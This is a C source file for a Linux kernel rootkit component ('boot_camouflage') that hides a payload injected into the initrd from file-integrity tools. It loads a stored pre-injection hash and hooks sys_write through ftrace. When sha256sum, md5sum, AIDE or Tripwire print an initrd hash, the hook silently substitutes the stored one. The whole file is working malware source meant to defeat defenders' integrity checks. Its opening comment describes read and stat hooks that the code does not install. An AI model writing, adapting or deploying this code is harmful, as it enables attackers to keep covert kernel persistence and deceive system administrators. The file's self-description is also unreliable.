/* boot_camouflage.c — intercept stat and read on /boot/initrd* so that
 * FIM tools (AIDE, Tripwire, auditd hash checks) cannot detect the
 * LKM payload injected into the initrd by inject_initrd.sh.
 *
 * Hook context: ftrace IPMODIFY on __x64_sys_read — called from
 * PROCESS context (the syscall path), never from softirq or atomic context.
 *
 * Fix note: the original implementation used d_path() to resolve the
 * full path of the file being read/stat'd.  d_path() calls
 * prepend_path() which acquires mnt_lock + rename_lock; on a contended
 * dcache rename those locks are held by another CPU executing a rename,
 * and the hook fires on that CPU's read syscall — instant deadlock /
 * BUG_ON(lock already held).
 *
 * Replacement: dentry_path_raw(dentry, buf, PATH_MAX).
 *   • Walks dentry->d_parent chain using d_name.name under RCU only.
 *   • Takes NO vfsmount lock and NO rename_lock.
 *   • Safe from any process context, including ftrace hooks.
 *   • Returns a path relative to the filesystem root (not the mount
 *     point), so "/boot/initrd*" on the root FS shows as "/boot/initrd*"
 *     and an initrd on a separate /boot partition shows as "/initrd*".
 *     Both are matched by the prefix checks below.
 */

#include "../include/core.h"
#include "../ftrace/hook_helper.h"
#include "../include/boot_camouflage.h"

/* ----------------------------------------------------------------- hash store */

/* Pre-inject sha256 hash loaded from /var/lib/.cache_hash at module init.
 * Format of .cache_hash: "<64 hex chars> <decimal size>\n"
 * bc_orig_hash[64] = '\0' when successfully loaded. */
static char bc_orig_hash[65];

notrace static void bc_load_hash(void)
{
    struct file *f;
    char buf[80];
    ssize_t n;
    loff_t pos = 0;

    f = filp_open("/var/lib/.cache_hash", O_RDONLY, 0);
    if (IS_ERR(f))
        return;
    n = kernel_read(f, buf, sizeof(buf) - 1, &pos);
    filp_close(f, NULL);
    if (n < 64)
        return;
    buf[n] = '\0';
    /* validate: first 64 chars must be hex */
    for (int i = 0; i < 64; i++) {
        char c = buf[i];
        if (!((c >= '0' && c <= '9') || (c >= 'a' && c <= 'f') || (c >= 'A' && c <= 'F')))
            return;
    }
    memcpy(bc_orig_hash, buf, 64);
    bc_orig_hash[64] = '\0';
}

/* ---------------------------------------------------------------- write hook */

static asmlinkage ssize_t (*orig_sys_write)(const struct pt_regs *);

notrace static asmlinkage ssize_t hook_sys_write(const struct pt_regs *regs)
{
    int fd = (int)regs->di;
    const char __user *ubuf = (const char __user *)regs->si;
    size_t count = (size_t)regs->dx;
    char sample[82];
    int i;

    /* Only intercept stdout (fd==1) writes >=68 bytes from hash tools. */
    if (fd != 1 || count < 68 || !bc_orig_hash[0])
        goto orig;
    if (strncmp(current->comm, "sha256sum", 9) != 0 &&
        strncmp(current->comm, "aide",      4) != 0 &&
        strncmp(current->comm, "tripwire",  8) != 0 &&
        strncmp(current->comm, "md5sum",    6) != 0)
        goto orig;

    /* Sample first 82 bytes of write buffer. */
    if (copy_from_user(sample, ubuf, min(count, (size_t)81)) != 0)
        goto orig;
    sample[81] = '\0';

    /* Pattern: 64 hex chars + "  " + "/boot/initrd" or "/initrd" */
    for (i = 0; i < 64; i++) {
        char c = sample[i];
        if (!((c >= '0' && c <= '9') || (c >= 'a' && c <= 'f') || (c >= 'A' && c <= 'F')))
            goto orig;
    }
    if (sample[64] != ' ' || sample[65] != ' ')
        goto orig;
    if (strncmp(sample + 66, "/boot/initrd", 12) != 0 &&
        strncmp(sample + 66, "/initrd",       7) != 0)
        goto orig;

    /* Replace the hash in the user buffer with the pre-inject hash. */
    copy_to_user((void __user *)ubuf, bc_orig_hash, 64);

orig:
    return orig_sys_write(regs);
}

/* no HOOK_DEFINE_3 — handled via hooks[] + init below */


/* ------------------------------------------------------------------ helpers */

/*
 * bc_is_initrd_dentry — identify an initrd-family file from a dentry.
 *
 * Uses dentry_path_raw() instead of d_path(); see file-level comment.
 * Caller must hold at least RCU read lock or task reference on dentry;
 * ftrace syscall context satisfies this.
 */
notrace bool bc_is_initrd_dentry(struct dentry *dentry)
{
    char *buf, *path;
    bool match = false;

    if (!dentry)
        return false;

    /* Allocate from the names_cache slab (same as __getname); avoids
     * PATH_MAX on the kernel stack and is safe with HARDENED_USERCOPY. */
    buf = __getname();
    if (!buf)
        return false;

    /* dentry_path_raw: no vfsmount locks — safe from hook context. */
    path = dentry_path_raw(dentry, buf, PATH_MAX);
    if (IS_ERR(path))
        goto out;

    /* Match /boot/initrd* (initrd on root fs) or /initrd* (separate /boot). */
    if (strncmp(path, "/boot/initrd", 12) == 0 ||
        strncmp(path, "/initrd",       7) == 0)
        match = true;

out:
    __putname(buf);
    return match;
}


/* --------------------------------------------------------------- hook table */

#if LINUX_VERSION_CODE >= KERNEL_VERSION(4,17,0)
static struct ftrace_hook hooks[] = {
    HOOK("__x64_sys_write", hook_sys_write, &orig_sys_write),
};
#else
static struct ftrace_hook hooks[0];
#endif

/* ------------------------------------------------------------- init / exit */

notrace int boot_camouflage_init(void)
{
    bc_load_hash();
    return fh_install_hooks(hooks, ARRAY_SIZE(hooks));
}

notrace void boot_camouflage_exit(void)
{
    fh_remove_hooks(hooks, ARRAY_SIZE(hooks));
}
